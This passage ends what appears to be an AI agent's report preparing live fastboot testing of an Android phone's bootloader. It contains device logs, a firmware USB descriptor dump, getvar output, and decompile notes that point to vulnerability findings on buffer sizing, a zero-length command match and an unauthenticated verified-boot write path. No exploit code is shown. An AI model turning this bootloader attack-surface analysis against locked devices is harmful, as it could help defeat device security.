  ClassGUID   : {3f966bd9-fa04-4ec5-991c-d326973b5128}
  ConfigFlags : 32
  HardwareID: USB\VID_18D1&PID_4EE7&REV_0414 USB\VID_18D1&PID_4EE7
```

### 6.4 setupapi.dev.log (selected lines)

```
>>>  [Device Install (DiShowUpdateDevice) - USB\VID_18D1&PID_D00D\1387A80D0013]
>>>  Section start 2026/12/16 15:29:12.355
     ndv:      Update Driver Software Wizard - USB\VID_18D1&PID_D00D\1387A80D0013
     dvi:           Searching for compatible ID(s):
     dvi:                usb\compat_vid_18d1&class_ff&subclass_42&prot_03
...
!    dvi:           Error 0xe0000228: There are no compatible drivers for this device.
...
>>>  [Device Install (DiShowUpdateDevice) - USB\VID_18D1&PID_D00D\1387A80D0013]
>>>  Section start 2026/12/16 16:47:09.618
      cmd: "C:\WINDOWS\system32\mmc.exe" C:\WINDOWS\system32\devmgmt.msc
     sto:      {Setup Import Driver Package: C:\WINDOWS\INF\oem60.inf} 16:47:57.335
!    pol:                Selected driver node does not match this device (force-install)
     flq:                          Copying '...\ssadadb2.inf_amd64_8c8c5b1266c646b9\amd64\ssadadb.sys' to 'C:\WINDOWS\system32\DRIVERS\ssadadb.sys'.
...
     dvi:           Class GUID of device changed to: {3f966bd9-fa04-4ec5-991c-d326973b5128}.
     ndv:           Marking non-present device 'USB\VID_18D1&PID_4EE7\BKG00129482' for reinstall.   (16:45:53, oem190.inf)
```

`C:\Windows\INF\oem60.inf`: `Class=USB`, `Provider="SAMSUNG Electronics Co., Ltd."`,
`Addservice = androidusb, ...`, `ServiceBinary = %10%\System32\Drivers\ssadadb.sys`,
`CatalogFile=ssadadb.cat`, `DriverVer=11/30/2012,5.30.14.0`.
`winusb.inf` (UTF-16): models `USB\MS_COMP_WINUSB`, `USB\Class_11&SubClass_00&Prot_00`,
`USB\Class_ff&SubClass_42&Prot_01`; no installed `oem*.inf`/`winusb.inf` mentions `PID_D00D`.

### 6.5 ABL descriptor template (`root\firmware\abl_unpacked2\abl_pe.efi`)

```
0005bdb0  12 01 10 02 00 00 00 40 d1 18 0d d0 00 01 01 02 03 01
0005bdd4  09 02 20 00 01 01 00 80 50 09 04 00 00 02 ff 42 03 04
0005bde4  07 05 81 02 00 02 00 07 05 01 02 00 02 01
device @0x5bdb0: bcdUSB=0x0210 VID=0x18d1 PID=0xd00d bcdDevice=0x0100
config wTotalLength=32 ifaces=1; iface class=0xff sub=0x42 proto=0x03;
ep 0x81 attr=0x02 maxpkt=512; ep 0x01 attr=0x02 maxpkt=512
```

### 6.6 Device tree (adb-only 4ee7)

```
device_tree_extracted\fstab\init_hw\init.msm.usb.configfs.rc:1354-1356
on property:sys.usb.config=adb && property:sys.usb.configfs=1
    write /config/usb_gadget/g1/idVendor 0x18d1
    write /config/usb_gadget/g1/idProduct 0x4ee7
:1362-1364  mtp,adb -> idVendor 0x18d1, idProduct 0x4ee2
```

### 6.7 `fastboot_getvar_all.txt` baseline (190 variables)

```
line 2:  (bootloader) model-name:juniper
line 5:  (bootloader) unlocked:no
line 8:  (bootloader) battery-soc-ok:yes
line 10: (bootloader) version-baseband:
line 11: (bootloader) version-bootloader:
line 185:(bootloader) secure:yes
line 186:(bootloader) serialno:1387a80d0013
line 187:(bootloader) product:trinket
line 188:(bootloader) is-userspace:no
line 189:(bootloader) max-download-size:804263936
line 190:(bootloader) kernel:uefi
(grep '(bootloader)' count = 190; no 'version:' variable)
```

### 6.8 Decompiles (arm, dispatch, getvar, download data phase)

- `root\abl_dec\ln_37808.c:46` — connect event arms 511 bytes into `qword_6B378`;
  `:130-139` — IN-complete: `v15=sub_3AD5C()` (byte_72414), `v17=sub_381F4()` (0x1000000),
  `v18 = byte_72414 ? sub_3AD4C() : qword_6B378`, `v16(1, v17, v18)`; `:69-82` — OUT-complete
  dispatches `sub_393D0(len, RX or download buffer)`.
- `root\abl_dec\ln_sub_395D0.c:161-176` — list walk `qword_72460`, `sub_2A56C(a2, node->name,
  node->len)`, on match call `handler(a2 + len, qword_72448, qword_72430)`.
- `root\abl_dec\ln_2a56c.c` — compare helper; `len == 0` returns 0 (match) before any deref.
- `root\abl_dec\ln_3d680.c:124-137` — named getvar walks `qword_72470`; else
  `"GetVar Variable Not found"`.
- `root\abl_dec\ln_393d0.c:41-54,82` — download state accumulates `qword_72430` until
  `qword_72428`; completion clears `byte_72414`; partial data re-arms `sub_381F4()` at
  `a2 + qword_72430`.
- `root\abl_dec\agent_abl_vuln_findings.md:44,127` — `sub_381F4` = min(remaining, 16 MiB) in
  download mode; 0x1000000 only in command mode into the 1 MiB RX.
- `root\abl_dec\agent_fastboot_reach_findings.md` §2 — 25-command table and dispatcher gate;
  no unauthenticated unlock; persist commands (`oem off-mode-charge`, charger-screen) are the
  only unauthenticated VB-write path.

### 6.9 Current PnP state (phone untouched, in Android)

```
Status Class                 InstanceId                                  FriendlyName
OK     WPD                   USB\VID_18D1&PID_4EE2&MI_00\6&26AD32FA&0&0000 Joy 4
OK     AndroidUsbDeviceClass USB\VID_18D1&PID_4EE2&MI_01\6&26AD32FA&0&0001 Android Composite ADB Interface
OK     USB                   USB\VID_18D1&PID_4EE2\BKG00129482           USB Composite Device
```

### 6.10 Shell elevation

```
user=DESKTOP-3S2KROU\Ignat elevated=False
```

---

## 7. Files touched

- `root\tools\fastboot_live.py` — **new** (driver; phases 0–3; offline-tested 24/24).
- `root\tools\test_fastboot_live.py` — **new** (offline SimABL tests).
- `root\tools\fastboot_rawusb.py` — **not modified** (76/76 unit tests still pass; still 0x4EE7).
- `agents_out\r2_41_fastboot_livetest_prep.md` — this report.
- No phone command was issued; no adb/reboot; no commit/push.
